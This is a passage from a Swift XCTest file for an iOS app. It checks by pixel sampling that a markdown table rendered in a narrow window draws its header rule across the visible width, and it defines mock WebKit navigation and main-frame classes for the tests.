        XCTAssertLessThanOrEqual(table.scroll.contentSize.width, table.scroll.bounds.width, "The fixture fits")

        let rule = try headerRule(in: table)
        XCTAssertGreaterThan(rule.leading, rule.middle * 0.7, "The leading edge shows its column")
        XCTAssertGreaterThan(rule.trailing, rule.middle * 0.7, "The trailing edge shows its column")
        attachHostedScreenshot(table.window, name: "narrow-table")
    }

    private struct HostedTable {
        let window: UIWindow
        let scroll: UIScrollView
    }

    private func hostTable(columns: Int) throws -> HostedTable {
        let row = { (cell: String) in "| " + (1...columns).map { "\(cell) \($0)" }.joined(separator: " | ") + " |" }
        let markdown = [row("Column"), "|" + String(repeating: " --- |", count: columns), row("Value"), row("Value")]
            .joined(separator: "\n")
        let window = try hostWindow(
            MarkdownRenderer(content: markdown)
                .padding(16)
                .frame(maxWidth: .infinity, maxHeight: .infinity, alignment: .top),
            size: HostedSize.phone,
            traits: { $0.userInterfaceStyle = .light }
        )
        let scroll = try XCTUnwrap(window.firstView(ofType: UIScrollView.self) { $0.bounds.width > 200 })
        return HostedTable(window: window, scroll: scroll)
    }

    /// The header rule's ink, its largest channel difference from the background, one point inside each visible edge
    /// of the table and at its middle.
    private func headerRule(in table: HostedTable) throws -> (leading: Double, middle: Double, trailing: Double) {
        let scale: CGFloat = 2
        let image = try XCTUnwrap(committedWindowImage(table.window, scale: scale))
        let data = try XCTUnwrap(image.dataProvider?.data)
        let bytes = try XCTUnwrap(CFDataGetBytePtr(data))
        let pixel = { (point: CGPoint) -> [Int] in
            let offset = Int(point.y * scale) * image.bytesPerRow + Int(point.x * scale) * (image.bitsPerPixel / 8)
            return (0..<3).map { Int(bytes[offset + $0]) }
        }
        let background = pixel(CGPoint(x: 2, y: 2))
        let ink = { (point: CGPoint) in Double(zip(pixel(point), background).map { abs($0 - $1) }.max() ?? 0) }

        let frame = table.scroll.convert(table.scroll.bounds, to: table.window)
        let visibleWidth = min(table.scroll.contentSize.width - table.scroll.contentOffset.x, frame.width)
        let leading = frame.minX + 1, trailing = frame.minX + visibleWidth - 1, middle = frame.minX + visibleWidth / 2
        // Text leaves gaps between words and columns; only a rule inks every sample across the middle half.
        let samples = stride(from: frame.minX + visibleWidth / 4, through: frame.minX + visibleWidth * 3 / 4, by: 2)
        let ruleY = try XCTUnwrap(
            stride(from: frame.minY, to: frame.maxY, by: 1 / scale).first { y in
                samples.allSatisfy { ink(CGPoint(x: $0, y: y)) > 8 }
            },
            "The header rule is drawn"
        )
        return (ink(CGPoint(x: leading, y: ruleY)), ink(CGPoint(x: middle, y: ruleY)), ink(CGPoint(x: trailing, y: ruleY)))
    }
}

/// A main-frame navigation the report's delegate decides on, as WebKit would hand it over.
private final class TopFrameNavigation: WKNavigationAction {
    private let destination: URLRequest
    private let type: WKNavigationType

    init(_ url: URL, type: WKNavigationType) {
        destination = URLRequest(url: url)
        self.type = type
        super.init()
    }

    override var request: URLRequest { destination }
    override var navigationType: WKNavigationType { type }
    override var targetFrame: WKFrameInfo? { MainFrame.shared }
}

/// One for the process: WebKit's `dealloc` of a frame it did not make traps.
private final class MainFrame: WKFrameInfo {
    static let shared = MainFrame()
    override var isMainFrame: Bool { true }
}
